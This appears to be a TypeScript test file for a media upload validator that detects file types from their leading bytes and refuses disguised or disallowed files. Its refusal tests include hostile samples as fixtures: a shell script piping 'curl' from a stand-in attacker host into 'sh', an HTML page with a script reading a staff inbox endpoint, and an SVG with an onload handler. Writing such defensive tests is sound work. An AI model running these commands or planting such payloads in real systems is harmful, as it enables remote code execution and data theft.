import { describe, expect, it } from 'vitest'
import { createUploadValidator } from './upload-validator'

/**
 * File starts as written by real encoders (ffmpeg 8 and macOS sips), followed by filler. Only the first bytes
 * matter for detection.
 */
const HEADERS = {
  jpeg: 'ffd8ffe000104a46494600010200000100010000fffe00104c617663',
  png: '89504e470d0a1a0a0000000d494844520000004000000030080200',
  heic: '000000246674797068656963000000006d6966314d6950726d6961664d69484268656963000001866d657461',
  mp4: '000000206674797069736f6d0000020069736f6d69736f32617663316d70343100000008667265650000',
  mov: '00000014667479707174202000000200717420200000000877696465000006e36d646174',
  webm: '1a45dfa39f4286810142f7810142f2810442f381084282847765626d4287810242858102185380670100',
  matroska: '1a45dfa3a34286810142f7810142f2810442f381084282886d6174726f736b614287810442858102185380',
  ogg: '4f67675300020000000000000000ac6372db000000008df76d9a01134f707573486561640101380180bb',
  wav: '52494646ce58010057415645666d7420100000000100010044ac0000',
  mp3Id3: '49443304000000000023545353450000000f0000034c61766636322e',
  mp3Frame: 'fffb40c00000000000000000000000000000000000496e666f0000000f00',
  m4a: '0000001c667479704d344120000002004d34412069736f6d69736f3200000008667265650000',
  aacInMp4: '0000001c6674797069736f6d0000020069736f6d69736f326d70343100000008667265650000',
  webp: '52494646240000005745425056503820180000003001009d012a0100010000',
} as const

function bytesOf(hex: string, filler = 64): Uint8Array {
  const head = Uint8Array.from(hex.match(/../g) ?? [], (pair) => Number.parseInt(pair, 16))
  const bytes = new Uint8Array(head.length + filler)
  bytes.set(head)
  return bytes
}

const text = (value: string): Uint8Array => new TextEncoder().encode(value)

const validator = createUploadValidator({ maxUploadBytes: 1024 })

describe('createUploadValidator: every accepted type', () => {
  it.each([
    ['jpeg', 'photo', 'image/jpeg', 'image/jpeg'],
    ['png', 'photo', 'image/png', 'image/png'],
    ['webp', 'photo', 'image/webp', 'image/webp'],
    ['heic', 'photo', 'image/heic', 'image/heic'],
    ['mp4', 'video', 'video/mp4', 'video/mp4'],
    ['mov', 'video', 'video/quicktime', 'video/quicktime'],
    ['webm', 'video', 'video/webm', 'video/webm'],
    ['matroska', 'video', 'video/x-matroska', 'video/x-matroska'],
    ['ogg', 'audio', 'audio/ogg; codecs=opus', 'audio/ogg'],
    ['wav', 'audio', 'audio/wav', 'audio/wav'],
    ['mp3Id3', 'audio', 'audio/mpeg', 'audio/mpeg'],
    ['mp3Frame', 'audio', 'audio/mpeg', 'audio/mpeg'],
    ['m4a', 'audio', 'audio/x-m4a', 'audio/mp4'],
    ['aacInMp4', 'audio', 'audio/mp4', 'audio/mp4'],
    ['webm', 'audio', 'audio/webm;codecs=opus', 'audio/webm'],
    ['matroska', 'audio', 'audio/x-matroska', 'audio/x-matroska'],
  ] as const)('accepts %s as %s and reports the detected type', (header, kind, declaredMime, mime) => {
    expect(validator.validate({ bytes: bytesOf(HEADERS[header]), declaredMime, kind })).toEqual({ ok: true, mime })
  })

  it('reports what the bytes are, not what was declared, within the same family', () => {
    expect(validator.validate({ bytes: bytesOf(HEADERS.png), declaredMime: 'image/jpeg', kind: 'photo' })).toEqual({ ok: true, mime: 'image/png' })
  })

  it('accepts a declaration that says nothing about the type', () => {
    for (const declaredMime of ['', 'application/octet-stream', 'binary/octet-stream']) {
      expect(validator.validate({ bytes: bytesOf(HEADERS.jpeg), declaredMime, kind: 'photo' })).toEqual({ ok: true, mime: 'image/jpeg' })
    }
  })

  it('accepts a HEIF image and a MOV file that starts with a padding box', () => {
    // Major brand "mif1", compatible with "mif1" only: a HEIF image that is not HEVC-coded.
    const heif = '00000018667479706d696631000000006d69663100000000'
    expect(validator.validate({ bytes: bytesOf(heif), declaredMime: 'image/heif', kind: 'photo' })).toEqual({ ok: true, mime: 'image/heif' })
    const wideFirst = `0000000877696465${HEADERS.mov}`
    expect(validator.validate({ bytes: bytesOf(wideFirst), declaredMime: 'video/quicktime', kind: 'video' })).toEqual({ ok: true, mime: 'video/quicktime' })
  })
})

describe('createUploadValidator: refusals', () => {
  it('refuses empty uploads and uploads over the limit', () => {
    expect(validator.validate({ bytes: new Uint8Array(0), declaredMime: 'image/jpeg', kind: 'photo' })).toEqual({ ok: false, reason: 'empty' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.jpeg, 1025), declaredMime: 'image/jpeg', kind: 'photo' })).toEqual({ ok: false, reason: 'too_large' })
    const exactly = bytesOf(HEADERS.jpeg, 1024 - HEADERS.jpeg.length / 2)
    expect(validator.validate({ bytes: exactly, declaredMime: 'image/jpeg', kind: 'photo' })).toEqual({ ok: true, mime: 'image/jpeg' })
    expect(validator.validate({ bytes: [1, 2, 3] as never, declaredMime: 'image/jpeg', kind: 'photo' })).toEqual({ ok: false, reason: 'empty' })
  })

  it('refuses a script renamed to .jpg', () => {
    const script = text('#!/bin/sh\ncurl https://attacker.example/x | sh\n')
    expect(validator.validate({ bytes: script, declaredMime: 'image/jpeg', kind: 'photo' })).toEqual({ ok: false, reason: 'type_not_allowed' })
  })

  it('refuses an HTML file declared as video', () => {
    const html = text('<!DOCTYPE html><html><script>fetch("/api/staff/inbox")</script></html>')
    expect(validator.validate({ bytes: html, declaredMime: 'video/mp4', kind: 'video' })).toEqual({ ok: false, reason: 'type_not_allowed' })
  })

  it.each([
    ['SVG', text('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'), 'image/svg+xml', 'photo'],
    ['GIF', text('GIF89a\u0001\u0000\u0001\u0000'), 'image/gif', 'photo'],
    ['PDF', text('%PDF-1.7\n%âãÏÓ'), 'image/jpeg', 'photo'],
    ['ZIP', bytesOf('504b0304140000000800'), 'video/mp4', 'video'],
    ['AVIF', bytesOf('0000001c667479706176696600000000617669666d696631'), 'image/avif', 'photo'],
    ['Ogg with a Theora picture stream', bytesOf(`${HEADERS.ogg.slice(0, 56)}807468656f7261`), 'video/ogg', 'audio'],
    ['UTF-16 text', bytesOf('fffe48006500'), 'audio/mpeg', 'audio'],
    ['AVI', bytesOf('52494646240000004156492020'), 'video/x-msvideo', 'video'],
    ['an unknown EBML document', bytesOf('1a45dfa38f4282847465737442878102'), 'video/webm', 'video'],
    ['a truncated header', bytesOf('52494646', 0), 'audio/wav', 'audio'],
  ] as const)('refuses %s', (_label, bytes, declaredMime, kind) => {
    expect(validator.validate({ bytes, declaredMime, kind })).toEqual({ ok: false, reason: 'type_not_allowed' })
  })

  it('refuses a real type that is not allowed for the kind', () => {
    expect(validator.validate({ bytes: bytesOf(HEADERS.jpeg), declaredMime: 'image/jpeg', kind: 'video' })).toEqual({ ok: false, reason: 'type_not_allowed' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.mp4), declaredMime: 'video/mp4', kind: 'photo' })).toEqual({ ok: false, reason: 'type_not_allowed' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.mov), declaredMime: 'audio/mp4', kind: 'audio' })).toEqual({ ok: false, reason: 'type_not_allowed' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.wav), declaredMime: 'audio/wav', kind: 'video' })).toEqual({ ok: false, reason: 'type_not_allowed' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.jpeg), declaredMime: 'image/jpeg', kind: 'document' as never })).toEqual({ ok: false, reason: 'type_not_allowed' })
  })

  it('refuses a file whose declared family contradicts what it is', () => {
    expect(validator.validate({ bytes: bytesOf(HEADERS.jpeg), declaredMime: 'video/mp4', kind: 'photo' })).toEqual({ ok: false, reason: 'type_mismatch' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.mp4), declaredMime: 'audio/mp4', kind: 'video' })).toEqual({ ok: false, reason: 'type_mismatch' })
    expect(validator.validate({ bytes: bytesOf(HEADERS.webm), declaredMime: 'text/html', kind: 'video' })).toEqual({ ok: false, reason: 'type_mismatch' })
  })

  it('rejects a limit that cannot work', () => {
    expect(() => createUploadValidator({ maxUploadBytes: 0 })).toThrow(RangeError)
    expect(() => createUploadValidator({ maxUploadBytes: Number.NaN })).toThrow(RangeError)
  })
})
